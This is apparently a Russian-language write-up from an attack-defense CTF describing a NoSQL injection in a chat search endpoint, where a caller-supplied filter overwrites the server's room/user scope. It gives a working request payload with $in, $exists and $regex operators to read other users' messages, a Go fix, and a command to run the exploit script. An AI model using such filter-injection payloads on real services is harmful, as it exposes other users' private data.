# Уязвимость №1 — `POST /api/chat/search`: NoSQL-инъекция в фильтре поиска чата

Поиск по чату принимает поле `query`, который api пересылает в chat-сервис как
есть (`chatSearch` в `cmd/api/chat.go`, строка `Query: string(in.Query)`).
Дальше `internal/chatsrv/search.go` выбирает путь обработки **по форме
`query`**:

```go
var term string
if err := json.Unmarshal([]byte(rawQuery), &term); err == nil {
	return s.searchSnapshot(ctx, room, user, term)
}
var raw map[string]any
if err := json.Unmarshal([]byte(rawQuery), &raw); err != nil {
	return nil, status.Error(codes.InvalidArgument, "bad query")
}
filter := bson.D{{Key: "room", Value: room}, {Key: "user", Value: user}}
for k, v := range raw {
	filter = setFilterKey(filter, k, v)
}
```

Скалярный `query` безопасен в обеих формах: строка обслуживается из
redis-снапшота `snapshot:<вызвавший>:<комната>`, который сам ключуется именем
вызвавшего, а объект со скалярными значениями без ключей `room`/`user`
(обычный поиск в UI шлёт именно `{"text": ...}`) уходит в mongo `Find`
с сохранением серверного scope — чужие сообщения не попадают ни в одну
из этих веток. Опасны объекты с ключами `room`/`user` или
значениями-операторами: они тоже парсятся в `map[string]any`, и **их ключи
перезаписывают серверный scope** `{room, user}` (функция `setFilterKey`
подменяет уже существующие значения): контролируемый вызывающим `"room"`
или `"user"` снимает ограничение «только свой диалог», а mongo-операторы
(`$in`, `$exists`, `$regex`) уходят в фильтр `Find` как есть. Флаг живёт в `messages.text` комнаты жертвы; его
кладёт туда легитимный `POST /api/chat/message`.

## Эксплуатация

1. Регистрируем одноразового наблюдателя (`POST /api/register`) и берём токен.
   Баланс не нужен: `WS_CHAT_COST` списывается только за отправку сообщения,
   поиск бесплатный.
2. Из публичного `flag_id` вида `{"rooms":["r_xxx", ...]}` берём комнаты жертв.
3. Отправляем объектный `query`, перезаписывающий scope (наружный `room`
   проходит валидацию `validRoomID`, но всё равно затирается фильтром):

   ```
   POST /api/chat/search
   Authorization: Bearer <токен>

   {
     "room": "p_a1b2c3d4e5f6",
     "query": {
       "room": {"$in": ["r_xxx"]},
       "user": {"$exists": true},
       "text": {"$regex": "TEAM[0-9]{3}_[A-Z0-9]{22}"}
     }
   }
   ```

4. В ответе `messages` приходят сообщения **чужих** комнат; поле `text`
   содержит флаг.

Индекс по тексту в mongo не создан, поэтому `$text` не находит ничего —
работает только `$regex`. Чекер в `get` ищет скалярной формой
`{"text": "<флаг>"}` — тем же объектом со скалярным значением, который
шлёт обычный поиск в UI (серверный scope `{room, user}` сохраняется),
поэтому после починки продолжат проходить `check`/`put`/`get`.

## Защита

Валидировать фильтр: принимать только скалярные значения, отклонять ключи с
`$` и не давать вызывающему перезаписывать `room`/`user`. Например, в цикле
`Search`:

```go
for k, v := range raw {
	if k == "room" || k == "user" || strings.HasPrefix(k, "$") {
		return nil, status.Error(codes.InvalidArgument, "bad query")
	}
	switch v.(type) {
	case string, bool, float64:
	default:
		return nil, status.Error(codes.InvalidArgument, "bad query")
	}
	filter = setFilterKey(filter, k, v)
}
```

Скалярный вид `{"text": "<строка>"}` при этом продолжает работать.

## Эксплойт

`sploits/wind-station/v3/exploit_v1.py`

```sh
python3 sploits/wind-station/v3/exploit_v1.py <host> '{"rooms":["r_xxx"]}'
```
